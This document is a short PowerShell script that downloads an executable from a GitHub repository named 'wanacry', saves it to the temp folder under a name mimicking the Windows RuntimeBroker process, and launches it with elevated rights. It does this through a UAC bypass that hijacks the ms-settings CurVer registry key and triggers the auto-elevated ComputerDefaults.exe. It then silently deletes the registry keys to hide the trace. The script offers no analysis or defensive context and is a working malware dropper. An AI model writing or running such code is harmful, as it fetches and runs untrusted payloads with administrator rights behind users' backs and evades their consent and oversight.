$ErrorActionPreference = 'SilentlyContinue'
$p = "$env:TEMP\rb_loader.exe"
Remove-Item $p -Force -EA SilentlyContinue
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
(New-Object Net.WebClient).DownloadFile('https://github.com/pika15zx/wanacry/raw/refs/heads/main/RuntimeBroker.exe', $p)

# CurVer redirect: point ms-settings at a custom ProgID, map that ProgID to our payload
New-Item -Path 'HKCU:\Software\Classes\.thm\Shell\Open\command' -Force | Out-Null
Set-ItemProperty -Path 'HKCU:\Software\Classes\.thm\Shell\Open\command' -Name '(default)' -Value $p -Force
Set-ItemProperty -Path 'HKCU:\Software\Classes\ms-settings' -Name 'CurVer' -Value '.thm' -Force

# Trigger via ComputerDefaults (same ms-settings handler, different auto-elevated binary)
Start-Process "$env:WINDIR\System32\ComputerDefaults.exe"

# Cleanup the hijack keys after a beat so they don't linger
Start-Sleep -Seconds 2
Remove-Item -Path 'HKCU:\Software\Classes\.thm' -Recurse -Force -EA SilentlyContinue
Remove-Item -Path 'HKCU:\Software\Classes\ms-settings' -Recurse -Force -EA SilentlyContinue